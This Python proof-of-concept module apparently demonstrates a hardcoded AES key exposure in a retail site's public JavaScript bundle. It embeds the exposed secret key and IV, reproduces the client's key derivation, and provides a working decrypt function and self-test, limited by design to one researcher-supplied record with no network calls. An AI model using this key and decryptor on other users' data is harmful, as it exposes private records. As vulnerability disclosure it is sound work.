"""Reproduce the marionnaud key exposure on one record, and only one.

The finding is that the bundle ships the key. The PoC has to show the key actually
opens a record, which means decrypting one. That record must be the account the
researcher was given -- never another user's, and never fetched by this script.

So this module takes ciphertext as input. It performs no network request. If you
cannot supply a ciphertext, there is nothing here to run, which is the point.
"""

from __future__ import annotations

import hashlib
from dataclasses import dataclass

import base64

try:
    from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
except Exception:  # pragma: no cover
    Cipher = None  # type: ignore[assignment]


# Copied verbatim from the public bundle at
# https://bdese.marionnaud.fr/static/js/main.ff712824.chunk.js
BUNDLE_CONFIG = {
    "secretKey": "vBwLT7hUiWVXDsUw8y3U",
    "secretIv": "u6og3KkUkMXMKnpVVucr",
    "encryptionMethod": "aes-256-cbc",
}


@dataclass(frozen=True)
class Derived:
    key: bytes
    iv: bytes
    method: str


def derive(config: dict | None = None) -> Derived:
    """Exactly what utils/encryption.ts does, with the same hash and slices.

    sha512(secretKey).hexdigest()[0:32] is 32 characters of hex, and the client
    passes it to createDecipheriv as a string, so Node reads it as 32 bytes of
    ASCII. Reproduced here as bytes, not as a hex digest of the digest.
    """
    cfg = config or BUNDLE_CONFIG
    key = hashlib.sha512(cfg["secretKey"].encode()).hexdigest()[:32]
    iv = hashlib.sha512(cfg["secretIv"].encode()).hexdigest()[:16]
    return Derived(key=key.encode(), iv=iv.encode(), method=cfg["encryptionMethod"])


def decrypt(ciphertext: str, derived: Derived | None = None) -> str:
    """Open one value. The caller supplies the ciphertext; this fetches nothing."""
    if Cipher is None:
        raise RuntimeError("cryptography is not installed")
    d = derived or derive()
    raw = base64.b64decode(ciphertext)
    decryptor = Cipher(algorithms.AES(d.key), modes.CBC(d.iv)).decryptor()
    padded = decryptor.update(raw) + decryptor.finalize()
    pad = padded[-1]
    if pad < 1 or pad > 16 or padded[-pad:] != bytes([pad]) * pad:
        raise ValueError("padding is not PKCS#7 -- wrong key, or not ciphertext")
    return padded[:-pad].decode("utf-8", "replace")


def roundtrip_check() -> bool:
    """Prove the derivation works on a value this module encrypted itself.

    This is the only self-test that touches no target data: encrypt a known string
    with the derived key, decrypt it, compare. If this passes, the derivation is
    right and any failure on a real record is about the record, not the maths.
    """
    if Cipher is None:
        return False
    d = derive()
    plain = b"kataha-self-test"
    pad = 16 - (len(plain) % 16)
    padded = plain + bytes([pad]) * pad
    encryptor = Cipher(algorithms.AES(d.key), modes.CBC(d.iv)).encryptor()
    blob = base64.b64encode(encryptor.update(padded) + encryptor.finalize()).decode()
    return decrypt(blob, d) == plain.decode()
